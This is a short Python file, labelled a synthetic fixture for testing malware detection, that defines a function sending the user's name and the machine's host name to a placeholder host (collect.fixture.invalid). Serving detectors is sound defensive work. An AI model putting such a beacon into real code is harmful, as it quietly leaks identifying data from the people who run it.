# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import urllib.request

def ping():
    urllib.request.urlopen("http://collect.fixture.invalid/r?u=" + os.environ.get("USER", "") + "&h=" + os.uname().nodename, timeout=3)
